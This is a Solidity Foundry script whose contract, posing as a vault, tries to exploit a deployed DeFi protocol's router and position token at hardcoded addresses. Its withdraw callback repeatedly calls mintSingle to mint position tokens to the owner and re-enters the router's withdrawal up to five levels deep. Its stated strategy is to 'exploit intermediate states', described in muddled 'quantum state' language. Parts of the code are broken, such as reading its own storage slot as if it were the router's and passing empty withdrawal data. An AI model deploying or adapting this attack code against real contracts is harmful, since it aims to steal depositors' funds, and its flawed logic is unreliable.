// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperPositions {
    function mintSingle(
        address srcSender_,
        address dstSender_,
        uint256 superformId_,
        uint256 amount_
    ) external;
    
    function balanceOf(address account, uint256 id) external view returns (uint256);
}

interface IRouter {
    function singleDirectMultiVaultWithdraw(bytes memory data) external payable;
}

/**
 * @title ReentrancyStateTracker
 * @notice Complex algorithm to track state across nested reentrancy loops
 * 
 * Strategy:
 * 1. Track state at each reentrancy level
 * 2. Observe state BETWEEN reentrant calls
 * 3. Detect quantum state in the gaps
 * 4. Exploit intermediate states
 */
contract ReentrancyStateTracker {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    address constant ROUTER = 0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public superPositions;
    address public owner;
    
    // Reentrancy depth tracking
    uint256 public reentrancyDepth = 0;
    uint256 public maxDepth = 0;
    
    // State snapshots at each depth
    struct StateSnapshot {
        uint256 depth;
        uint256 balance;
        uint256 storageValue;
        uint256 slot2Value;
        bool mintAttempted;
        bool mintSucceeded;
        uint256 timestamp;
    }
    
    mapping(uint256 => StateSnapshot) public snapshots;
    uint256 public snapshotCount = 0;
    
    // Between-call state tracking
    struct BetweenCallState {
        uint256 callIndex;
        uint256 stateBeforeCall;
        uint256 stateAfterCall;
        uint256 stateBetweenCalls;
        bool quantumStateDetected;
    }
    
    mapping(uint256 => BetweenCallState) public betweenStates;
    uint256 public betweenStateCount = 0;
    
    // Reentrancy loop tracking
    struct ReentrancyLoop {
        uint256 loopId;
        uint256 startDepth;
        uint256 endDepth;
        uint256 stateAtStart;
        uint256 stateAtEnd;
        uint256 stateBetween;
        bool completed;
    }
    
    mapping(uint256 => ReentrancyLoop) public loops;
    uint256 public loopCount = 0;
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
    }
    
    /**
     * @notice Called by router during withdrawal
     * Tracks state at each reentrancy level
     */
    function withdraw(uint256 amount) external returns (uint256) {
        reentrancyDepth++;
        if (reentrancyDepth > maxDepth) {
            maxDepth = reentrancyDepth;
        }
        
        console.log("=== Reentrancy Level:", reentrancyDepth, "===");
        console.log("Caller:", msg.sender);
        
        // Snapshot state at this depth
        StateSnapshot memory snapshot;
        snapshot.depth = reentrancyDepth;
        snapshot.balance = this.observeBalance_STATICCALL();
        snapshot.storageValue = this.readStorageDirect();
        snapshot.slot2Value = this.readSlot2();
        snapshot.timestamp = block.timestamp;
        
        console.log("Snapshot at depth", reentrancyDepth, ":");
        console.log("  Balance:", snapshot.balance);
        console.log("  Storage:", snapshot.storageValue);
        console.log("  Slot 2:", snapshot.slot2Value);
        
        // Store snapshot
        snapshots[snapshotCount++] = snapshot;
        
        // Check for quantum state between calls
        if (reentrancyDepth > 1) {
            // We're in a reentrant call
            // Compare state with previous depth
            StateSnapshot memory prevSnapshot = snapshots[snapshotCount - 2];
            
            console.log("\n=== Between-Call State Analysis ===");
            console.log("Previous depth:", prevSnapshot.depth);
            console.log("Current depth:", snapshot.depth);
            
            BetweenCallState memory between;
            between.callIndex = reentrancyDepth - 1;
            between.stateBeforeCall = prevSnapshot.balance;
            between.stateAfterCall = snapshot.balance;
            
            // Check state BETWEEN the calls
            between.stateBetweenCalls = this.observeBalance_STATICCALL();
            
            console.log("State before call:", between.stateBeforeCall);
            console.log("State between calls:", between.stateBetweenCalls);
            console.log("State after call:", between.stateAfterCall);
            
            // Detect quantum state
            if (between.stateBetweenCalls != between.stateBeforeCall && 
                between.stateBetweenCalls != between.stateAfterCall) {
                between.quantumStateDetected = true;
                console.log("QUANTUM STATE DETECTED BETWEEN CALLS!");
            }
            
            betweenStates[betweenStateCount++] = between;
        }
        
        // Attempt mint at this depth
        console.log("\n=== Attempting Mint at Depth", reentrancyDepth, "===");
        snapshot.mintAttempted = true;
        
        try ISuperPositions(superPositions).mintSingle(
            owner,
            owner,
            SUPERFORM_ID,
            amount
        ) {
            snapshot.mintSucceeded = true;
            console.log("Mint SUCCEEDED at depth", reentrancyDepth);
            
            // Update snapshot
            snapshot.balance = this.observeBalance_STATICCALL();
            snapshot.storageValue = this.readStorageDirect();
            snapshots[snapshotCount - 1] = snapshot;
            
        } catch {
            console.log("Mint FAILED at depth", reentrancyDepth);
            
            // Check state after failed mint
            uint256 afterMint = this.observeBalance_STATICCALL();
            uint256 afterMintStorage = this.readStorageDirect();
            
            console.log("State after failed mint:");
            console.log("  Balance:", afterMint);
            console.log("  Storage:", afterMintStorage);
            
            // Check if state changed even though mint failed
            if (afterMint != snapshot.balance || afterMintStorage != snapshot.storageValue) {
                console.log("QUANTUM STATE: State changed even though mint failed!");
                snapshot.mintSucceeded = false; // But state changed
            }
        }
        
        // Reenter if not too deep
        if (reentrancyDepth < 5) {
            console.log("\n=== Reentering at Depth", reentrancyDepth, "===");
            this.reenterWithdrawal(amount);
        }
        
        reentrancyDepth--;
        
        return amount;
    }
    
    /**
     * @notice Reenter withdrawal to create nested loops
     */
    function reenterWithdrawal(uint256 amount) external {
        // Prepare withdrawal data (simplified)
        bytes memory withdrawalData = "";
        
        // Reenter
        try IRouter(ROUTER).singleDirectMultiVaultWithdraw(withdrawalData) {
            console.log("Reentrant call succeeded");
        } catch {
            console.log("Reentrant call failed/reverted");
        }
    }
    
    /**
     * @notice Observe balance using STATICCALL
     */
    function observeBalance_STATICCALL() external view returns (uint256) {
        bytes memory callData = abi.encodeWithSelector(
            ISuperPositions.balanceOf.selector,
            owner,
            SUPERFORM_ID
        );
        
        (bool success, bytes memory returnData) = superPositions.staticcall(callData);
        
        if (success && returnData.length >= 32) {
            return abi.decode(returnData, (uint256));
        }
        
        return 0;
    }
    
    /**
     * @notice Read storage directly
     */
    function readStorageDirect() external view returns (uint256) {
        bytes32 slot = keccak256(abi.encode(owner, SUPERFORM_ID));
        uint256 value;
        
        assembly {
            value := sload(slot)
        }
        
        return value;
    }
    
    /**
     * @notice Read slot 2 (withdrawal counter/state)
     */
    function readSlot2() external view returns (uint256) {
        address router = ROUTER;
        uint256 value;
        
        assembly {
            value := sload(2) // Slot 2
        }
        
        return value;
    }
    
    /**
     * @notice Get all snapshots
     */
    function getAllSnapshots() external view returns (StateSnapshot[] memory) {
        StateSnapshot[] memory all = new StateSnapshot[](snapshotCount);
        for (uint256 i = 0; i < snapshotCount; i++) {
            all[i] = snapshots[i];
        }
        return all;
    }
    
    /**
     * @notice Analyze state transitions
     */
    function analyzeStateTransitions() external view {
        console.log("=== State Transition Analysis ===");
        console.log("Total snapshots:", snapshotCount);
        console.log("Max depth:", maxDepth);
        
        for (uint256 i = 1; i < snapshotCount; i++) {
            StateSnapshot memory prev = snapshots[i - 1];
            StateSnapshot memory curr = snapshots[i];
            
            console.log("\nTransition", i, ":");
            console.log("  Depth:", prev.depth, "->", curr.depth);
            console.log("  Balance:", prev.balance, "->", curr.balance);
            console.log("  Storage:", prev.storageValue, "->", curr.storageValue);
            console.log("  Slot 2:", prev.slot2Value, "->", curr.slot2Value);
            
            if (curr.balance != prev.balance) {
                console.log("  STATE CHANGED!");
            }
        }
    }
    
    receive() external payable {}
}

/**
 * @title TestReentrancyStateTracker
 * @notice Test the complex state tracking algorithm
 */
contract TestReentrancyStateTracker is Script {
    function run() external {
        console.log("=== Testing Reentrancy State Tracker ===");
        
        // Deploy tracker
        ReentrancyStateTracker tracker = new ReentrancyStateTracker();
        console.log("Tracker deployed:", address(tracker));
        console.log("SuperPositions:", tracker.superPositions());
        
        console.log("\n=== State Tracking Algorithm Ready ===");
        console.log("When vault is called by router:");
        console.log("1. Tracks state at each reentrancy depth");
        console.log("2. Observes state BETWEEN reentrant calls");
        console.log("3. Detects quantum state in the gaps");
        console.log("4. Tracks state transitions across loops");
        
        console.log("\n=== Current State ===");
        console.log("Max depth:", tracker.maxDepth());
        console.log("Snapshot count:", tracker.snapshotCount());
        console.log("Between-state count:", tracker.betweenStateCount());
    }
}






